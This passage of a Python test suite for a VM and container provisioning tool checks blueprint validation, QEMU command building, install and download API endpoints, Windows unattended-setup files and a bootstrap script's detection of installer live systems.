    assert v({"source": {"kind": "iso", "url": "https://x/y.iso"}, "access": {"kind": "cloud-init"}, "system": {"family": "apt"}})
    assert v({"source": {"kind": "cloud-image", "url": "https://x/y.qcow2"}, "access": {"kind": "none"}, "system": {"family": "apt"}})
    assert v({"source": {"kind": "iso", "url": "https://x/y.iso"}, "access": {"kind": "unattended"}, "system": {"family": "apt"}})
    assert v({"source": {"kind": "disk", "file": "/x"}, "access": {"kind": "none"}, "system": {"firmware": "coreboot"}})
    # A plain machine from a disk: no family needed; its settings say how it's built.
    blueprints.save("old-vm", blueprints.custom_manifest("old-vm", {"file": "/srv/old.vdi"},
                                                         {"source_kind": "disk", "access": "none", "system": {"firmware": "bios"}}))
    name, _ = machines.add("old-vm")
    s = machines.load_settings(name)
    assert s["GUEST_INSTALL"] == "plain" and s["GUEST_SOURCE_KIND"] == "disk" and s["GUEST_FIRMWARE"] == "bios"
    # Windows' blueprint: its install files and its drivers' ISO.
    w = blueprints.load("windows-11")
    assert {"install/autounattend.xml", "install/provision.ps1"} <= set(w.files)
    assert machines.catalog()["windows-11"]["virtio_url"].endswith("virtio-win.iso")
    prov = w.files["install/provision.ps1"].read_text()
    code = "\n".join(ln for ln in prov.splitlines() if not ln.lstrip().startswith("#"))
    assert "vs_BuildTools" not in code and "aqt" not in code


def test_a_bios_machine_has_no_uefi_firmware(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest.providers import qemu
    layout = config.Layout(tmp_path / "home")
    layout.init()
    blueprints.save("old-vm", blueprints.custom_manifest("old-vm", {"file": "/srv/old.vdi"},
                                                         {"source_kind": "disk", "access": "none", "system": {"firmware": "bios"}}))
    machines.add("old-vm", name="old")
    g = guests.load("old", layout)
    files = qemu.Files(disk=tmp_path / "d.qcow2", vars=tmp_path / "v.fd", qmp=tmp_path / "q", pid=tmp_path / "p", serial=tmp_path / "s")
    cmd = qemu.build_command(g, "run", files, port=2222, ovmf_code="/x/OVMF_CODE.fd", name="t")
    assert not any("pflash" in a for a in cmd)
    inst = qemu.build_command(g, "install", qemu.Files(**{**files.__dict__, "install_iso": tmp_path / "i.iso"}),
                              port=2222, ovmf_code="/x/OVMF_CODE.fd", name="t", vnc=tmp_path / "vnc", progress_cmd="serve")
    joined = " ".join(inst)
    assert "bootindex=0" in joined and "bootindex=1" in joined and "guestfwd=tcp:10.0.2.100:80-cmd:serve" in joined
    assert "-vnc unix:" in joined


def test_the_install_endpoints(daemon):  # noqa: F811
    import asyncio
    import os
    from test_daemon import client_for
    machines.add("debian-13", desktop="xfce", name="ih")
    stage = daemon.layout.state / "install-ih"
    stage.mkdir(parents=True)
    (stage / "install.json").write_text(json.dumps({"started": 1, "source": "x.iso", "kind": "iso"}))
    (stage / "pid").write_text(str(os.getpid()))           # "running": this process
    (stage / "report.json").write_text(json.dumps({"os": "linux", "name": "Debian 13", "family": "apt"}))

    async def go():
        c, h = await client_for(daemon)
        x = await (await c.get("/api/v1/images/ih/install", headers=h)).json()
        assert x["installing"] and x["report"]["name"] == "Debian 13" and "10.0.2.100/bootstrap" in x["lines"]["linux"]
        assert (await c.post("/api/v1/images/ih/install/stop", headers=h)).status == 409      # no QMP socket
        await c.close()
    asyncio.run(go())


def test_windows_has_a_base_and_a_setup_layer(tmp_path, monkeypatch):
    from wjtest import RECIPES, config
    from wjtest.catalog import guests, layers
    from wjtest.providers import qemu
    layout = config.Layout(tmp_path / "home")
    layout.init()
    machines.add("windows-11", name="w11")
    vm = qemu.VM(guests.load("w11", layout), layout)
    # The base: the unattended install's files (and the blueprint); the setup: wjtest's.
    base, setup = vm.base_hash(), vm.setup_hash()
    blueprints.save("win-mine", {"blueprint": {"extends": "windows-11"}},
                    {"install/provision.ps1": "# my own\n" + (RECIPES / "blueprints/windows/install/provision.ps1").read_text()})
    machines.add("win-mine", name="w2")
    vm2 = qemu.VM(guests.load("w2", layout), layout)
    assert vm2.base_hash() != base and vm2.setup_hash() != setup        # (the setup's names its machine)
    prov = (RECIPES / "blueprints/windows/install/provision.ps1").read_text()
    code = "\n".join(ln for ln in prov.splitlines() if not ln.lstrip().startswith("#"))
    assert "OpenSSH" in code and "AutoAdminLogon" not in code and "wjtest-session" not in code and "powercfg" not in code
    win = (RECIPES / "setup/windows.ps1").read_text()
    assert "AutoAdminLogon" in win and "wjtest-session" in win and "powercfg" in win
    # Built over SSH on the base, like Linux's.
    seen = {}

    class FakeVM:
        def __init__(self):
            self.cmds = []

        def ssh(self, cmd, **kw):
            self.cmds.append(cmd)
            import subprocess
            return subprocess.CompletedProcess(cmd, 0, "", "")

        def scp(self, *args):
            seen["scp"] = args
            return True

    def build(g, layout_, parent, out, *, kind, key, hashed, work):
        seen.update(kind=kind, out=out, hashed=hashed, parent=parent.disk.name)
        fv = FakeVM()
        work(fv)
        seen["cmds"] = fv.cmds
    monkeypatch.setattr(layers, "build", build)
    image = tmp_path / "img"
    image.mkdir()
    vm.setup_layer(image)
    assert seen["kind"] == "setup" and seen["out"] == image / "setup" and seen["hashed"] == setup and seen["parent"] == "base.qcow2"
    assert {Path(p).name for p in seen["scp"][:-1]} == {"windows.ps1", "wjtest-session.ps1", "wjtest-desktop.ps1", "wjtest-hidden.vbs"}
    assert seen["scp"][-1] == "tester@127.0.0.1:C:/wjtest-setup/"
    assert any("windows.ps1" in c and "powershell" in c for c in seen["cmds"])


def test_a_custom_image_tried_again_reuses_its_blueprint(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for
    body = {"name": "install-amd64-minimal-gentoo-20261101t164556z", "source": {"url": "https://x/install.iso"},
            "source_kind": "iso", "access": "bootstrap", "system": {}}

    async def go():
        c, h = await client_for(daemon)
        r1 = await (await c.post("/api/v1/blueprints/custom", json=body, headers=h)).json()
        r2 = await c.post("/api/v1/blueprints/custom", json=body, headers=h)       # the same image again
        assert not r1["reused"] and r2.status == 200 and (await r2.json())["reused"]
        other = await c.post("/api/v1/blueprints/custom", json={**body, "source": {"url": "https://x/other.iso"}}, headers=h)
        assert other.status == 409 and "another image" in await other.text()
        # The machine's name: 48 characters at most, and the error says so.
        bad = await c.post("/api/v1/machines", json={"from": body["name"], "desktop": "console", "build": False}, headers=h)
        assert bad.status >= 400 and "up to 48 characters" in await bad.text()
        await c.close()
    asyncio.run(go())


def test_blueprints_changed_on_disk_are_noticed(daemon):  # noqa: F811
    import shutil
    assert daemon.blueprints_changed() is False                 # the first look: nothing to compare with
    blueprints.save("deb-w", {"blueprint": {"extends": "debian-13"}})
    assert daemon.blueprints_changed() is True                  # one more
    assert daemon.blueprints_changed() is False
    shutil.rmtree(blueprints.user_dir() / "deb-w")              # removed behind wjtestd's back
    assert daemon.blueprints_changed() is True


def test_failed_versions_and_machines_with_disks_can_be_removed(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for
    machines.add("debian-13", desktop="console", name="gm")
    imgs = daemon.layout.images / "gm"
    cur, failed = imgs / "20261122", imgs / "20261123"
    for v in (cur, failed):
        v.mkdir(parents=True)
    (cur / "base.qcow2").write_bytes(b"x")
    (cur / "image.json").write_text('{"layout": "flat"}')
    (imgs / "current").symlink_to("20261122")
    (failed / "base.failed.qcow2").write_bytes(b"x")          # a stopped install, kept by an older wjtest

    async def go():
        c, h = await client_for(daemon)
        assert (await c.delete("/api/v1/images/gm/versions/20261122", headers=h)).status == 409        # current
        r = await c.delete("/api/v1/images/gm/versions/20261123", headers=h)
        assert r.status == 200, await r.text()
        assert not failed.exists() and cur.exists()
        assert (await c.delete("/api/v1/images/gm/versions/..", headers=h)).status == 404
        r = await c.delete("/api/v1/machines/gm", headers=h)
        assert r.status == 409 and "with its disks" in await r.text()
        r = await c.delete("/api/v1/machines/gm?images=1", headers=h)
        job = await r.json()
        assert r.status == 200 and job["argv"] == ["vm", "rm", "gm"], job
        await c.close()
    asyncio.run(go())


def test_the_install_page_before_the_install_vm_starts(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for
    blueprints.save("gentoo", blueprints.custom_manifest("gentoo", {"url": "https://x/install.iso"},
                                                         {"source_kind": "iso", "access": "bootstrap", "system": {}}))
    machines.add("gentoo", name="slow-gt")                 # "slow": the fake build runs a second

    async def go():
        c, h = await client_for(daemon)
        x = await (await c.get("/api/v1/images/slow-gt/install", headers=h)).json()
        assert not x["installing"] and not x["preparing"] and "10.0.2.100/bootstrap" in x["lines"]["linux"]
        job = await (await c.post("/api/v1/images/slow-gt/create", headers=h)).json()
        await asyncio.sleep(0.3)
        x = await (await c.get("/api/v1/images/slow-gt/install", headers=h)).json()
        assert x["preparing"] and x["job"] == job["id"] and x["lines"]["windows"]       # getting ready: the ISO first
        await c.close()
    asyncio.run(go())


def test_an_empty_images_folder_is_no_disk(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for
    machines.add("debian-13", desktop="console", name="em")
    (daemon.layout.images / "em").mkdir(parents=True)        # what a cancelled first build left

    async def go():
        c, h = await client_for(daemon)
        t = await (await c.get("/api/v1/targets", headers=h)).json()
        assert next(v for v in t["vms"] if v["guest"] == "em")["has_disks"] is False
        r = await c.delete("/api/v1/machines/em", headers=h)
        assert r.status == 200, await r.text()
        assert not (daemon.layout.images / "em").exists() and "em" not in machines.names()
        await c.close()
    asyncio.run(go())


@pytest.mark.parametrize("cmdline,mounts,live", [
    # The installers' live systems.
    ("BOOT_IMAGE=/boot/gentoo root=/dev/ram0 init=/linuxrc cdroot dokeymap", "none / tmpfs rw 0 0\n", True),
    ("BOOT_IMAGE=/casper/vmlinuz boot=casper quiet", "/cow / overlay rw 0 0\n", True),
    ("BOOT_IMAGE=/live/vmlinuz boot=live components", "overlay / overlay rw 0 0\n", True),
    ("BOOT_IMAGE=vmlinuz root=live:CDLABEL=Fedora rd.live.image", "/dev/mapper/live-rw / ext4 rw 0 0\n", True),
    ("BOOT_IMAGE=vmlinuz archisobasedir=arch archisolabel=ARCH_2026", "airootfs / overlay rw 0 0\n", True),
    ("modules=loop,squashfs modloop=/boot/modloop-virt alpine_dev=cdrom:iso9660", "rootfs / rootfs rw 0 0\n", True),
    ("quiet", "/dev/sr0 / iso9660 ro 0 0\n", True),
    # Installed systems: an ext4 or btrfs partition, LVM, an encrypted root, a whole-disk one.
    ("BOOT_IMAGE=/boot/vmlinuz root=UUID=1234 ro quiet", "/dev/vda2 / ext4 rw 0 0\n", False),
    ("root=/dev/vda3 rootflags=subvol=@", "/dev/vda3 / btrfs rw 0 0\n", False),
    ("root=/dev/mapper/vg-root ro", "/dev/mapper/vg-root / xfs rw 0 0\n", False),
    ("rd.luks.uuid=abcd root=/dev/mapper/root", "/dev/mapper/root / ext4 rw 0 0\n", False),
    ("root=PARTUUID=9 rootfstype=ext4 modules=sd-mod,usb-storage,ext4", "/dev/vda3 / ext4 rw 0 0\n", False),
])
def test_the_bootstrap_refuses_an_installers_live_system(tmp_path, cmdline, mounts, live):
    import subprocess
    from wjtest import RECIPES
    proc = tmp_path / "proc"
    proc.mkdir()
    (proc / "cmdline").write_text(cmdline + "\n")
    (proc / "mounts").write_text("proc /proc proc rw 0 0\n" + mounts)
    r = subprocess.run(["sh", str(RECIPES / "bootstrap" / "bootstrap.sh")], capture_output=True, text=True, timeout=20,
                       env={"PATH": "/usr/bin:/bin", "WJTEST_PROC": str(proc), "WJTEST_CHECK_ONLY": "1"})
    if live:
        assert r.returncode == 1 and "installer's live system" in r.stderr and "nothing was changed" in r.stderr, r.stderr
    else:
        assert r.returncode == 0 and "not a live system" in r.stdout, (r.stdout, r.stderr)
    forced = subprocess.run(["sh", str(RECIPES / "bootstrap" / "bootstrap.sh")], capture_output=True, text=True, timeout=20,
                            env={"PATH": "/usr/bin:/bin", "WJTEST_PROC": str(proc), "WJTEST_CHECK_ONLY": "1", "WJTEST_FORCE": "1"})
    assert forced.returncode == 0                               # WJTEST_FORCE=1: past the check


def test_a_blank_disk_is_not_a_machine(tmp_path):
    import shutil
    import subprocess
    from wjtest.providers import qemu
    if not shutil.which("qemu-img") and not shutil.which("qemu-io"):
        pytest.skip("needs qemu-img")
    blank = tmp_path / "blank.qcow2"
    subprocess.run(["qemu-img", "create", "-q", "-f", "qcow2", str(blank), "32G"], check=True)
    assert qemu.disk_is_blank(blank)
    raw = tmp_path / "installed.raw"
    with open(raw, "wb") as f:                                  # 100 MiB of data: a system's worth
        f.write(b"\x01" * 100 * 1024 * 1024)
    installed = tmp_path / "installed.qcow2"
    subprocess.run(["qemu-img", "convert", "-O", "qcow2", str(raw), str(installed)], check=True)
    assert not qemu.disk_is_blank(installed)


def test_downloads_say_which_machine_wants_each_iso(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for
    dl = daemon.layout.downloads
    dl.mkdir(parents=True, exist_ok=True)
    for n in ("26100.1742.240906-0331.ge_release_svc_refresh_CLIENT_LTSC_EVAL_x64FRE_en-us.iso",
              "virtio-win-0.1.302.iso", "install-amd64-minimal-20261101T164556Z.iso", "something-else.iso"):
        (dl / n).write_bytes(b"x")
    machines.add("windows-11", name="win")
    blueprints.save("gentoo", blueprints.custom_manifest(
        "gentoo", {"url": "https://distfiles.gentoo.org/releases/amd64/install-amd64-minimal-20261101T164556Z.iso"},
        {"source_kind": "iso", "access": "bootstrap", "system": {}}))
    machines.add("gentoo", name="gm")

    async def go():
        c, h = await client_for(daemon)
        files = {f["name"]: f for f in (await (await c.get("/api/v1/downloads", headers=h)).json())["files"]}
        win = files["26100.1742.240906-0331.ge_release_svc_refresh_CLIENT_LTSC_EVAL_x64FRE_en-us.iso"]
        assert win["manual"] and "win" in win["wanted"]
        assert "win" in files["virtio-win-0.1.302.iso"]["wanted"] and not files["virtio-win-0.1.302.iso"]["manual"]
        gentoo = files["install-amd64-minimal-20261101T164556Z.iso"]
        assert not gentoo["manual"] and gentoo["wanted"] == ["gm"]           # Gentoo's, not Windows'
        assert files["something-else.iso"]["wanted"] == [] and not files["something-else.iso"]["manual"]
        await c.close()
    asyncio.run(go())


def test_a_live_machine_boots_its_iso_after_its_disk(tmp_path):
    from wjtest import config
    from wjtest.catalog import guests
    from wjtest.providers import qemu
    layout = config.Layout(tmp_path / "home")
    layout.init()
    machines.add("debian-13", desktop="console", name="lv")
    g = guests.load("lv", layout)
    f = qemu.Files(disk=tmp_path / "d.qcow2", vars=tmp_path / "v.fd", qmp=tmp_path / "q", pid=tmp_path / "p",
                   serial=tmp_path / "s")
    plain = " ".join(qemu.build_command(g, "run", f, port=2222, ovmf_code="/x/OVMF_CODE.fd", name="t"))
    assert "media=cdrom" not in plain and "if=virtio" in plain                 # unchanged without an ISO
    f.live_iso = tmp_path / "live.iso"
    live = " ".join(qemu.build_command(g, "run", f, port=2222, ovmf_code="/x/OVMF_CODE.fd", name="t"))
    assert f"media=cdrom,readonly=on,file={tmp_path / 'live.iso'}" in live
    assert "virtio-blk-pci,drive=hd0,bootindex=0" in live and "bootindex=1" in live    # the disk first, then the CD


def test_custom_docker_targets_list_and_go_with_their_blueprint(daemon, monkeypatch):  # noqa: F811
    import asyncio
    from test_daemon import client_for

    from wjtest import util
    monkeypatch.setattr(util, "engine", lambda any_mode=False: None)           # no engine: nothing built
    blueprints.save("ubu-xfce", {"blueprint": {"extends": "debian-13-xfce", "version": "2"}, "source": {"kind": "container", "image": "ubuntu:22.04"},
                                 "system": {"family": "apt", "distro": "ubuntu-22.04"}})

    async def go():
        c, h = await client_for(daemon)
        t = {x["target"]: x for x in (await (await c.get("/api/v1/containers", headers=h)).json())["targets"]}
        assert t["ubu-xfce"]["custom"] and t["ubu-xfce"]["version"] == "2" and t["ubu-xfce"]["extends"] == "debian-13-xfce"
        assert t["debian-13-xfce"]["custom"] is False
        assert (await c.delete("/api/v1/containers/debian-13-xfce?blueprint=1", headers=h)).status == 409       # built in: stays
        r = await c.delete("/api/v1/containers/ubu-xfce?blueprint=1", headers=h)                     # not built: the blueprint
        assert r.status == 200, await r.text()
        assert not blueprints.find("ubu-xfce")
        await c.close()
    asyncio.run(go())


def test_a_container_builds_pull_shows_its_progress(daemon):  # noqa: F811
    import asyncio
    from test_daemon import client_for

    async def go():
        c, h = await client_for(daemon)
        job = await (await c.post("/api/v1/containers/debian-13-xfce/build", headers=h)).json()
        await asyncio.sleep(0.5)
        # What a build's log says while Docker pulls the base image (BuildKit's progress).
        daemon.jobs.log_path(job["id"]).write_text("#4 [1/2] FROM docker.io/library/debian:13\n"
                                                   "#4 sha256:ba08 12.58MB / 30.07MB 1.3s\n")
        st = await (await c.get(f"/api/v1/jobs/{job['id']}/status", headers=h)).json()
        assert st["progress"] == 41 and st["line"] == "pulling the image: 12.58MB of 30.07MB", st
        await c.close()
    asyncio.run(go())


def test_the_catalog_is_read_again_only_when_a_blueprint_changes(monkeypatch):
    calls = []
    real = machines._catalog_uncached
    monkeypatch.setattr(machines, "_catalog_uncached", lambda: calls.append(1) or real())
    machines._catalog_cache = (None, None)
    a = machines.catalog()
    machines.catalog()
    assert len(calls) == 1                                      # cached
    a["debian-13"]["desc"] = "changed by a caller"              # a copy: the cache isn't touched
    assert machines.catalog()["debian-13"]["desc"] == "Debian 13"
    blueprints.save("deb-c", {"blueprint": {"extends": "debian-13"}})
    assert "deb-c" in machines.catalog() and len(calls) == 2    # a change: read again


def test_cancel_kills_only_its_own_vms(tmp_path):
    import subprocess
    import sys
    from wjtest.providers import qemu
    image = tmp_path / "img"
    image.mkdir()
    other = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])   # not QEMU
    try:
        (image / "pid").write_text(str(other.pid))           # a stale pid file naming it
        qemu.stop_vms_of(image, None)
        assert other.poll() is None                          # left alone
    finally:
        other.kill()


def test_windows_versions_extend_the_family(tmp_path):
    # OS families: the answer file and provision.ps1 are the family's; a version's
    # own address replaces the family's without losing its drivers CD.
    from wjtest.catalog import machines
    fam = blueprints.load("windows")
    assert fam.abstract and {"install/autounattend.xml", "install/provision.ps1"} <= set(fam.files)
    w11 = blueprints.load("windows-11")
    assert not w11.abstract and w11.file_owner["install/provision.ps1"] == "windows"
    assert w11.manifest["source"]["drivers"].endswith("virtio-win.iso") and w11.manifest["source"]["kind"] == "iso"
    assert w11.manifest["source"]["aarch64"]["url"] and w11.manifest["system"]["firmware"] == "uefi-secure"
    w10 = blueprints.load("windows-10")
    assert w10.manifest["system"]["firmware"] == "uefi" and w10.file_owner["install/autounattend.xml"] == "windows-10"
    assert "url" not in w10.manifest["source"] and w10.manifest["source"]["drivers"]
    cat = machines.catalog()
    assert "windows" not in cat and "macos" not in cat and "windows-11" in cat
    # The contract: values wjtest fills in, well-formed XML, the files there.
    m, files = w11.manifest, dict(w11.files)
    assert blueprints.install_problems(m, files) == []
    assert any("@COMPUTER@" in e for e in blueprints.install_problems(m, {**files, "install/autounattend.xml": "<a>@COMPUTER@</a>"}))
    assert any("not well-formed" in e for e in blueprints.install_problems(m, {**files, "install/autounattend.xml": "<a><b></a>"}))
    assert any("install/provision.ps1 missing" in e for e in blueprints.install_problems(m, {"install/autounattend.xml": files["install/autounattend.xml"]}))
    with pytest.raises(ui.Fatal, match="not well-formed"):
        blueprints.save("win-bad", {"blueprint": {"extends": "windows-11"}}, {"install/autounattend.xml": "<a><b></a>"})
